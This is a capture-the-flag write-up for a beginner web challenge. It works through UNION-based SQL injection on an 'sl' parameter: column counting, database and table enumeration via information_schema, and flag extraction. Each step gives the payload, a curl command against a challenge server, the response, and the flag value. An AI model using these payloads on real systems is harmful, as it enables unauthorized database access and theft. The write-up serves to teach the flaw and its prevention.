# OWASP Level 0x17 – UNION-Based SQL Injection

**Category:** Web  
**Vulnerability:** SQL Injection (UNION-based)  
**CWE:** CWE-89 – Improper Neutralization of Special Elements Used in an SQL Command  
**Difficulty:** Beginner

## 1. Understanding the Challenge

The challenge page displayed:

> A team is formed by the Union of all its members.

The word **Union** caught my attention because `UNION` is an SQL operator used to combine the results of multiple SELECT queries.

The page also provided a form asking us to choose a number between 1 and 9.

After inspecting the HTML, I found that the form submitted a GET request using the parameter `sl`:

```html
<input type="number" name="sl" min="1" max="9">
```

This meant we could interact with the application through the `sl` parameter.

## 2. Identifying the Number of Columns

I started by testing the `ORDER BY` clause to determine how many columns the original SQL query contained.

I tested the following payloads through the `sl` parameter:

```sql
1 ORDER BY 1
```

```sql
1 ORDER BY 2
```

```sql
1 ORDER BY 3
```

The first two worked, but `ORDER BY 3` produced an SQL error.

This indicated that the original query contained **two columns**.

Knowing the number of columns is important because a UNION query must return the same number of columns as the original query.

## 3. Confirming UNION-Based SQL Injection

Next, I tested whether I could inject my own SELECT query using `UNION`.

I used:

```sql
-1 UNION SELECT 1,2
```

I sent it through the terminal:

```bash
curl -sG "http://51.20.129.205:5023/" --data-urlencode "sl=-1 UNION SELECT 1,2"
```

The response displayed:

```text
2
```

This confirmed that the second column of our injected query was reflected on the webpage.

We had successfully confirmed a UNION-based SQL Injection vulnerability.

## 4. Finding the Database Name

After confirming the injection, I wanted to identify the database being used by the application.

I used MySQL's `database()` function:

```sql
-1 UNION SELECT 1,database()
```

Terminal command:

```bash
curl -sG "http://51.20.129.205:5023/" --data-urlencode "sl=-1 UNION SELECT 1,database()"
```

The response displayed:

```text
members
```

Therefore, the database name was:

```text
members
```

## 5. Discovering the Tables

After identifying the database, the next step was to enumerate its tables.

I queried `information_schema.tables`, which contains metadata about database tables.

I used:

```sql
-1 UNION SELECT 1,group_concat(table_name)
FROM information_schema.tables
WHERE table_schema=database()
```

Terminal command:

```bash
curl -sG "http://51.20.129.205:5023/" --data-urlencode "sl=-1 UNION SELECT 1,group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()"
```

The response displayed:

```text
member,s3cr3t
```

We discovered two tables:

- `member`
- `s3cr3t`

The second table name looked particularly interesting, so I decided to investigate it further.

## 6. Finding the Column in the s3cr3t Table

Now that we knew the table name, we needed to discover its column names.

For this, I queried `information_schema.columns`.

I used:

```sql
-1 UNION SELECT 1,group_concat(column_name)
FROM information_schema.columns
WHERE table_name='s3cr3t'
```

Terminal command:

```bash
curl -sG "http://51.20.129.205:5023/" --data-urlencode "sl=-1 UNION SELECT 1,group_concat(column_name) FROM information_schema.columns WHERE table_name='s3cr3t'"
```

The response displayed:

```text
flag
```

This revealed that the `s3cr3t` table contained a column named `flag`.

## 7. Retrieving the Flag

Now we had all the information required:

- Database: `members`
- Table: `s3cr3t`
- Column: `flag`

I used the following UNION query to retrieve its contents:

```sql
-1 UNION SELECT 1,group_concat(flag) FROM s3cr3t
```

Terminal command:

```bash
curl -sG "http://51.20.129.205:5023/" --data-urlencode "sl=-1 UNION SELECT 1,group_concat(flag) FROM s3cr3t"
```

The application returned:

```text
oswap{7a297788954a25a849269518985ead6d}
```

## 8. Flag

```text
oswap{7a297788954a25a849269518985ead6d}
```

## 9. Understanding the Vulnerability

SQL Injection occurs when an application inserts untrusted user input directly into an SQL query without properly handling it.

In this challenge, the `sl` GET parameter was vulnerable to SQL injection.

By injecting a UNION SELECT statement, we were able to combine our own query results with the application's original query.

We used this to:

1. Determine the number of columns in the original query.
2. Confirm that the second column was reflected on the webpage.
3. Retrieve the database name using `database()`.
4. Enumerate table names using `information_schema.tables`.
5. Enumerate column names using `information_schema.columns`.
6. Retrieve the flag from the `s3cr3t` table.

## 10. Key Takeaways

- UNION-based SQL Injection can expose data from other database tables.
- `ORDER BY` can help determine the number of columns in a query.
- `information_schema` is useful for enumerating database metadata in MySQL.
- `database()` reveals the currently selected database.
- User-controlled input should never be directly concatenated into SQL queries.
- Prepared statements and parameterized queries help prevent SQL Injection.
